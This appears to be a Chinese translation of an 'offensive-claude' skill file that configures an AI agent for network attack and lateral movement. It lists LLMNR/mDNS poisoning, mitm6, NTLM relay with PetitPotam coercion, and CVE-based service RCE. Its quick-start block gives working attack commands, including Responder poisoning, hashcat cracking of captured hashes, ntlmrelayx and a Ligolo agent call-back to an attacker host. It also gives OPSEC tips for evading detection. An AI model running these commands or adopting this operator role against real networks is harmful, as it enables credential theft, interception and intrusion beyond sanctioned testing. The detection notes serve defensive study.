---
name: network-attack
title: 网络攻击与横向移动
description: 当攻击网络或横向移动时使用 —— L2/L3 投毒（LLMNR/mDNS、ARP/DHCP、mitm6）、强制认证 + NTLM 中继（CVE-2025-33073）、TUN 代理转发（Ligolo-ng/Chisel）、MitM、网络服务 RCE（CVE-2024-38077）、WPA2/WPA3 无线
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, network-attack]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/network-attack/SKILL.md
license: MIT
author: hypnguyen1209
---

# 网络攻击与横向移动

## 何时启用

- 从无认证的线路位置或初始立足点进行内部网络渗透测试
- 二层/三层投毒以捕获凭据（LLMNR/NBT-NS/mDNS、ARP/DHCP、IPv6 mitm6）
- 从网络发起强制认证 + NTLM 中继（签名/EPA 映射、CVE-2025-33073 反射）
- 跨网段代理转发 / 隧道（Ligolo-ng、Chisel、SSH、DNS 隧道）
- 流量拦截 / MitM（bettercap、RDP/SSH/STARTTLS 降级、cookie 窃取）
- 网络服务利用（SMB/RDP/RDL/NEGOEX RCE、MSSQL/WinRM/LDAP 滥用）
- 无线评估（WPA2 捕获/破解、WPA3-Transition 降级、邪恶双胞胎 802.1X）
- 对于 AD 特定的中继目标（LDAP RBCD/shadow-creds、ADCS ESC8、Kerberos 中继）以及票据/DCSync 工作，移交至 `active-directory-attack`。

## 技术映射

| 技术 | ATT&CK | CWE | 参考 | 脚本 |
|-----------|--------|-----|-----------|--------|
| LLMNR/NBT-NS/mDNS 投毒（Responder） | T1557.001 | CWE-300 | references/l2-attacks.md | scripts/responder_loot_parser.py |
| ARP 欺骗 MitM | T1557.002 | CWE-300 | references/l2-attacks.md | scripts/bettercap_mitm.sh |
| DHCP 饥饿 / 恶意 DHCP | T1557.003 | CWE-300 | references/l2-attacks.md | - |
| IPv6 接管（mitm6 DHCPv6/DNS → 中继） | T1557.001 | CWE-300 | references/l2-attacks.md | scripts/mitm6_relay_launcher.sh |
| STP 根桥劫持 / VLAN 跳转（DTP、802.1Q） | T1599 | CWE-284 | references/l2-attacks.md | scripts/vlan_hop.py |
| 强制认证（PetitPotam/PrinterBug/DFSCoerce/WebDAV） | T1187 | CWE-294 | references/coercion-relay-network.md | scripts/relay_target_finder.py |
| NTLM 中继（SMB/MSSQL/WinRM） | T1557.001 | CWE-294 | references/coercion-relay-network.md | scripts/relay_target_finder.py |
| NTLM 反射 → SYSTEM（CVE-2025-33073） | T1187, T1557.001 | CWE-287 | references/coercion-relay-network.md | scripts/relay_target_finder.py |
| TUN 代理转发（Ligolo-ng autoroute/multiplayer） | T1090.001 | CWE-923 | references/pivoting-tunneling.md | scripts/pivot_autoroute.sh |
| HTTP-SOCKS 隧道（Chisel）/ SSH 代理转发 | T1090.001, T1572 | CWE-923 | references/pivoting-tunneling.md | scripts/pivot_autoroute.sh |
| DNS 隧道（iodine/dnscat2） | T1071.004, T1572 | CWE-923 | references/pivoting-tunneling.md | - |
| 流量拦截 / sslstrip / DNS 欺骗 | T1557, T1040 | CWE-319 | references/mitm-interception.md | scripts/bettercap_mitm.sh |
| RDP/SSH/STARTTLS MitM 与降级 | T1557, T1185 | CWE-300 | references/mitm-interception.md | scripts/bettercap_mitm.sh |
| MadLicense RDL RCE（CVE-2024-38077） | T1210 | CWE-122 | references/protocol-rce.md | scripts/net_service_scan.py |
| NEGOEX 可蠕虫 RCE（CVE-2025-47981） | T1210 | CWE-122 | references/protocol-rce.md | scripts/net_service_scan.py |
| RMCAST RCE（CVE-2025-21307）/ RDS（CVE-2025-24035/45） | T1210 | CWE-787 | references/protocol-rce.md | scripts/net_service_scan.py |
| SMB EternalBlue（MS17-010）遗留 | T1210 | CWE-119 | references/protocol-rce.md | scripts/net_service_scan.py |
| MSSQL xp_cmdshell / 链接爬取、WinRM、LDAP 回传 | T1210, T1021.006 | CWE-89 | references/protocol-rce.md | scripts/net_service_scan.py |
| WPA2 握手/PMKID 破解 | T1110 | CWE-326 | references/wireless-attacks.md | scripts/wifi_attack.sh |
| WPA3-Transition 降级（Dragonblood） | T1557 | CWE-757 | references/wireless-attacks.md | scripts/wifi_attack.sh |
| 邪恶双胞胎 WPA-Enterprise（802.1X）凭据捕获 | T1556 | CWE-295 | references/wireless-attacks.md | scripts/wifi_attack.sh |
| KRACK 密钥重装（CVE-2017-13077..88） | T1557 | CWE-323 | references/wireless-attacks.md | - |
| FragAttacks（CVE-2020-24586/87/88） | T1040 | CWE-345 | references/wireless-attacks.md | - |
| WPS pixie-dust / 在线 PIN 爆破 | T1110 | CWE-330 | references/wireless-attacks.md | - |

## 快速开始

```bash
# 1. 拿下网段 —— 先被动分析，然后投毒 + 收集哈希
responder -I eth0 -A                                   # 先分析（静默）
responder -I eth0 -wd                                  # 投毒 LLMNR/NBT-NS/mDNS+WPAD
python3 scripts/responder_loot_parser.py --logs /usr/share/responder/logs --outdir loot
hashcat -m 5600 loot/hashes_NTLMv2.txt rockyou.txt -r best64.rule

# 2. IPv6 路径（通常是最快的 DA）：mitm6 + 中继到 LDAPS -> RBCD
sudo bash scripts/mitm6_relay_launcher.sh corp.local eth0 ldaps-rbcd dc01.corp.local

# 3. 映射中继攻击面，然后强制认证 + 中继（CVE-2025-33073 反射候选）
python3 scripts/relay_target_finder.py 10.0.0.0/24 -o relay_targets.txt --json surface.json
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -socks &
python3 PetitPotam.py -d corp.local -u user -p 'Pass' <RELAY_IP> <TARGET>

# 4. 圈定服务 RCE 攻击面（MadLicense/NEGOEX/RDS/SMB）
python3 scripts/net_service_scan.py 10.0.0.0/24 --json services.json

# 5. 向更深处代理转发（TUN，无需 proxychains）
bash scripts/pivot_autoroute.sh ligolo 0.0.0.0 11601
#   目标上的 agent：./agent -connect <ATTACKER>:11601 -ignore-cert -retry ；然后 'autoroute'

# 6. 无线入口（注意 PSK+SAE+MFP-off = 易受 WPA3 降级攻击）
sudo bash scripts/wifi_attack.sh mon-up wlan0 && sudo bash scripts/wifi_attack.sh scan wlan0mon
sudo bash scripts/wifi_attack.sh wpa3dg wlan0 wlan1mon "CorpWiFi" 6
```

## OPSEC 与检测（摘要）

| 技术 | 遥测 / IOC | 检测（Sigma / EDR） | OPSEC 备注 |
|-----------|-----------------|--------------------------|------------|
| LLMNR/NBT-NS/mDNS 投毒 | 单台主机应答大量名称；针对工作站的 4624/4625 类型 3 突发 | Sigma 名称解析投毒规则；通过 GPO 禁用 LLMNR/NBT-NS | `-A` 模式静默；完整模式会应答一切 —— 范围要收紧 |
| mitm6 IPv6 接管 | 恶意 DHCPv6（UDP 547）；端点 IPv6 DNS 变更；4741 计算机添加 | Zeek 恶意 DHCPv6 规则；RA-Guard/DHCPv6-Guard | 非常嘈杂（整个 VLAN）；设置 MachineAccountQuota=0；删除创建的账号/RBCD |
| ARP/DNS 欺骗 MitM | 重复 MAC、网关 MAC 变更、恶意 DNS 应答 | DAI、arpwatch、DNS 来源白名单 | 半双工会减少 ARP 流量；退出时恢复表；HSTS 会使 sslstrip 失效 |
| 强制认证 + 中继 | EFSR/RPRN/DFSNM RPC；来自异常主机的 SMB→服务 | RPC Filter 日志；枚举 signing:False 的目标 | 强制认证是“设计如此”；需要关闭签名/EPA；SMB 签名可使其失效 |
| NTLM 反射（CVE-2025-33073） | 4624/4648 对自身的 NTLM 登录；新增 AD DNS A 记录 + 强制认证 | Sigma 自身 NTLM 登录；marshalled-DNS 检测（2025-06 补丁） | 需要 signing:False；删除构造的 DNS 记录；打补丁+签名均可修复 |
| Ligolo/Chisel/SSH 代理转发 | 到外部 IP 的长时单条 TLS；转发节点上的反向监听 | NDR 对 Go TLS 的 JA3/JA4；信标/`-retry`；磁盘上的二进制 | 在 443 上运行代理以混入流量；重命名 agent；目标上无需管理员权限 |
| DNS 隧道 | 大量长随机子域；TXT/NULL 比例高 | NDR DNS 隧道熵/长度分析 | 限速/抖动；用 A/CNAME 代替 TXT；仅外泄小数据 |
| 服务 RCE（MadLicense/NEGOEX/EternalBlue） | 服务崩溃/重启（SCM 7031）；扫描器对 445/3389/1688 的扇出 | 崩溃遥测；补丁级别；NSE smb-vuln | 内存破坏 = DoS 风险；绝不对可蠕虫漏洞进行喷洒；实验室验证并签字确认 |
| WPA2/PMKID 捕获 | deauth 管理帧洪泛（抓握手）；PMKID 被动获取 | WIDS deauth 告警；802.11w/MFP 可阻止 deauth | 优先被动 PMKID；短时定向 deauth 突发 |
| WPA3-Transition 降级 | 同一 SSID 出现第二个 BSSID；通告 PSK+SAE+MFP-off | WIPS 恶意 AP；Transition-Disable 位 | 恶意 AP 会持续发送信标 —— 尽量减少空口暴露；仅 WPA3+MFP 可防御 |
| 邪恶双胞胎 802.1X | 恶意 BSSID；RADIUS 服务器证书不匹配 | WIPS；客户端服务器证书校验 | 依赖请求方不校验证书；EAP-TLS 可防御 |

## 深度分析

- **references/l2-attacks.md** —— LLMNR/NBT-NS/mDNS 投毒（Responder、WebDAV 转发、NTLMv1 降级）、ARP/DHCP 欺骗、IPv6 接管（mitm6 + ntlmrelayx，2025 年回潮）、STP 根桥劫持与 VLAN 跳转（DTP、802.1Q 双重标签）。
- **references/coercion-relay-network.md** —— 中继攻击面映射（SMB 签名/EPA、RelayKing）、强制认证（PetitPotam/PrinterBug/DFSCoerce/WebDAV + RPC Filter）、NTLM 中继到 SMB/MSSQL/WinRM、**CVE-2025-33073 NTLM 反射 → SYSTEM**。将 AD 目标移交至 `active-directory-attack`。
- **references/pivoting-tunneling.md** —— Ligolo-ng（TUN/gVisor、autoroute、v0.8 multiplayer、双重转发、ligolo-mp）、Chisel HTTP-SOCKS、SSH `-D`/`-J`、DNS 隧道（iodine/dnscat2）、proxychains 链式代理、工具选择矩阵。
- **references/mitm-interception.md** —— bettercap 内联 MitM、sslstrip（HSTS 限制）、DNS 欺骗、RDP MitM（PyRDP/Seth、NLA）、STARTTLS 剥离、SSH TOFU MitM、cookie/会话窃取。
- **references/protocol-rce.md** —— CVE-2024-38077 MadLicense（RDL）、CVE-2025-47981 NEGOEX（可蠕虫）、CVE-2025-21307 RMCAST、CVE-2025-24035/45 RDS、MS17-010 EternalBlue、MSSQL xp_cmdshell/链接爬取、WinRM、LDAP 回传。
- **references/wireless-attacks.md** —— WPA2 握手/PMKID 破解、WPA3-Transition 降级（Dragonblood；DragonShift/eaphammer，2024-2025 复现）、邪恶双胞胎 WPA-Enterprise MSCHAPv2 捕获、KRACK 密钥重装、FragAttacks、WPS pixie-dust/在线 PIN 爆破、hashcat 工作流。对于非 Wi-Fi 无线电（Bluetooth/BLE、Zigbee、Z-Wave、LoRaWAN/Sub-GHz）请参见 `wireless-rf` 技能。

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/network-attack/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
